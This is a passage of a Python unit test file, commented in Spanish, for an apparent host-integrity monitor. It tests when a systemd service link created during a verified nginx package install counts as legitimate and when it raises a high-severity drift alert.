    def test_the_enable_link_a_verified_package_creates_while_installing_is_not_an_alert(self):
        """`apt install nginx` (lima-lab, Debian 13): el postinst crea multi-user.target.wants/nginx.service y salía un
        alto con «revertir» de Tier 2. Solo se adopta con las cuatro condiciones; fuera de ellas, el aviso de siempre."""
        from arx.modules import pkgtx, provenance
        window = {"t0": 0.0, "t1": None, "ver": "1.26", "kind": "configure"}

        def check(link, meta, owner="nginx", intact=True, inside=True):
            with mock.patch.object(pkgtx, "verified_owner", lambda p: owner), \
                    mock.patch.object(provenance, "intact", lambda p, k: intact), \
                    mock.patch.object(pkgtx, "transaction", lambda name, ts: window if inside else None):
                return self.g._package_enabled(link, meta)
        link, meta = self._enable_link()
        self.assertTrue(check(link, meta))
        self.assertFalse(check(link, meta, inside=False))   # `systemctl enable` a mano, después: aviso
        self.assertFalse(check(link, meta, owner=None))     # una unidad que no es de un paquete firmado
        self.assertFalse(check(link, meta, intact=False))   # la unidad del paquete, alterada
        self.assertFalse(check(*self._enable_link(link_dir="sysinit.target.wants")))  # su [Install] no pide eso
        self.assertFalse(check(*self._enable_link(name="sshd.service")))              # otro nombre (un alias)
        rel_link, rel_meta = self._enable_link()
        rel_meta["link"] = os.path.relpath(rel_meta["link"], os.path.dirname(rel_link))
        self.assertTrue(check(rel_link, rel_meta))          # un enlace relativo cuenta igual
        with mock.patch.object(pkgtx, "verified_owner", side_effect=RuntimeError("dpkg no contesta")):
            self.assertFalse(self.g._package_enabled(link, meta))

    def test_drift_adopts_the_link_only_when_its_package_enabled_it(self):
        sealed = {}
        now = {"/etc/systemd/system/multi-user.target.wants/nginx.service":
               {"g": "systemd", "link": "/usr/lib/systemd/system/nginx.service", "mode": 0o777, "uid": 0, "gid": 0}}
        found, adopt = self.i.drift(sealed, now, package_enabled=lambda p, m: True)
        self.assertEqual(found, [])
        self.assertTrue(adopt["/etc/systemd/system/multi-user.target.wants/nginx.service"]["by_package"])
        found, adopt = self.i.drift(sealed, now, package_enabled=lambda p, m: False)
        self.assertEqual([f["sev"] for f in found], ["high"])
        self.assertEqual(adopt, {})


if __name__ == "__main__":
    unittest.main()
